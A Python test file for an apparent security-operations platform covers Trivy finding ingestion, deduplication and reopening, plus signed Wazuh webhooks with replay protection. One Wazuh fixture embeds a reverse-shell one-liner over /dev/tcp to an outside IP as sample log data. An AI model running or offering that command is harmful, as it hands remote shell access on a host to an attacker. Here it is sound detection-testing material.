import json
import time

from fastapi.testclient import TestClient

from app.connectors.router import compute_webhook_signature
from app.main import app


def _login(client: TestClient, user_id: str) -> dict[str, str]:
    res = client.post("/api/v1/auth/token", json={"user_id": user_id})
    assert res.status_code == 200
    return {"Authorization": f"Bearer {res.json()['access_token']}"}


def test_scan_centre_blind_spot_coverage_and_trivy_dedup_reopen():
    with TestClient(app) as client:
        soc = _login(client, "usr-apex-soc")

        # Initial coverage: 5 of 6 Apex assets scanned (ast-upi-recon-worker is an explicit blind spot)
        centre_before = client.get("/api/v1/connectors/centre", headers=soc).json()
        assert centre_before["total_eligible_assets"] == 6
        assert centre_before["unscanned_blind_spots_count"] == 1
        assert centre_before["blind_spot_assets"][0]["asset_id"] == "ast-upi-recon-worker"

        # Ingest Trivy vulnerability on unscanned blind-spot asset -> creates OCSF 2002 finding & lifts coverage to 100%
        trivy_payload = {
            "asset_id": "ast-upi-recon-worker",
            "VulnerabilityID": "CVE-2026-41990",
            "PkgName": "openssl",
            "InstalledVersion": "3.1.2",
            "FixedVersion": "3.1.7",
            "Severity": "CRITICAL",
            "Target": "upi-recon-worker:latest",
            "Title": "OpenSSL buffer over-read in X.509 parser",
        }
        r1 = client.post("/api/v1/ingest/trivy", json=trivy_payload, headers=soc)
        assert r1.status_code == 200
        created = r1.json()
        assert created["status"] == "created"
        assert created["occurrence_count"] == 1
        finding_id = created["finding_id"]

        centre_after = client.get("/api/v1/connectors/centre", headers=soc).json()
        assert centre_after["unscanned_blind_spots_count"] == 0
        assert centre_after["scan_coverage_pct"] == 100.0

        # Duplicate Trivy payload -> deduplicated without creating second finding
        r2 = client.post("/api/v1/ingest/trivy", json=trivy_payload, headers=soc)
        assert r2.status_code == 200
        assert r2.json()["status"] == "deduplicated"
        assert r2.json()["finding_id"] == finding_id
        assert r2.json()["occurrence_count"] == 2

        # Verify & close finding, then re-ingest same vulnerability -> regression transitions closed -> reopened (DOC-11)
        assert client.post(f"/api/v1/findings/{finding_id}/verify", headers=soc).status_code == 200
        assert client.patch(f"/api/v1/findings/{finding_id}/stage", json={"stage": "closed"}, headers=soc).status_code == 200

        r3 = client.post("/api/v1/ingest/trivy", json=trivy_payload, headers=soc)
        assert r3.status_code == 200
        assert r3.json()["status"] == "reopened"
        f360 = client.get(f"/api/v1/findings/{finding_id}", headers=soc).json()
        assert f360["lifecycle_stage"] == "reopened"
        assert f360["verified_rescan"] is False
        assert f360["occurrence_count"] == 3


def test_signed_wazuh_webhook_replay_protection_and_dlq():
    with TestClient(app) as client:
        soc = _login(client, "usr-apex-soc")
        admin = _login(client, "usr-apex-admin")

        wazuh_body = json.dumps(
            {
                "asset_id": "ast-edge-vpn-gw01",
                "agent": {"name": "mum-dmz-vpn-gw-01"},
                "rule": {
                    "id": "100991",
                    "level": 13,
                    "description": "Suspicious reverse shell spawned from VPN daemon",
                    "mitre": {"id": ["T1059.004", "T1190"]},
                },
                "full_log": "uid=0(/bin/sh -i >& /dev/tcp/198.51.100.42/443 0>&1)",
            }
        ).encode("utf-8")

        # 1. Forged signature rejected with 401 + SECURITY_DENY audit entry
        ts_now = str(int(time.time()))
        forged = client.post(
            "/api/v1/ingest/webhook/tenant-apex-bank/wazuh",
            content=wazuh_body,
            headers={
                "Content-Type": "application/json",
                "X-CyberSentinel-Timestamp": ts_now,
                "X-CyberSentinel-Signature": "sha256=deadbeef",
            },
        )
        assert forged.status_code == 401

        # 2. Expired timestamp (>300s) rejected against replay
        stale_ts = str(int(time.time()) - 900)
        stale_sig = compute_webhook_signature("whsec_apex_wazuh_dev_hmac_secret", stale_ts, wazuh_body)
        replayed = client.post(
            "/api/v1/ingest/webhook/tenant-apex-bank/wazuh",
            content=wazuh_body,
            headers={
                "Content-Type": "application/json",
                "X-CyberSentinel-Timestamp": stale_ts,
                "X-CyberSentinel-Signature": stale_sig,
            },
        )
        assert replayed.status_code == 401

        # 3. Valid HMAC-signed webhook creates OCSF 2004 finding & links into Knowledge Graph
        valid_sig = compute_webhook_signature("whsec_apex_wazuh_dev_hmac_secret", ts_now, wazuh_body)
        ok = client.post(
            "/api/v1/ingest/webhook/tenant-apex-bank/wazuh",
            content=wazuh_body,
            headers={
                "Content-Type": "application/json",
                "X-CyberSentinel-Timestamp": ts_now,
                "X-CyberSentinel-Signature": valid_sig,
            },
        )
        assert ok.status_code == 200
        assert ok.json()["status"] == "created"
        f_graph = client.get(f"/api/v1/findings/{ok.json()['finding_id']}/graph", headers=soc)
        assert f_graph.status_code == 200
        assert any(n["id"] == "node-asset-ast-edge-vpn-gw01" for n in f_graph.json()["nodes"])

        # 4. Malformed Prowler payload routes cleanly to DLQ (422) and redacts raw excerpt for Platform Admin
        bad = client.post("/api/v1/ingest/prowler", json={"broken": "missing_required_fields"}, headers=soc)
        assert bad.status_code == 422
        assert bad.json()["status"] == "dlq"

        admin_centre = client.get("/api/v1/connectors/centre", headers=admin).json()
        assert admin_centre["blind_spot_assets"] == []
        assert admin_centre["dlq_errors"][0]["raw_excerpt"] == "[REDACTED_FOR_PLATFORM_ADMIN]"
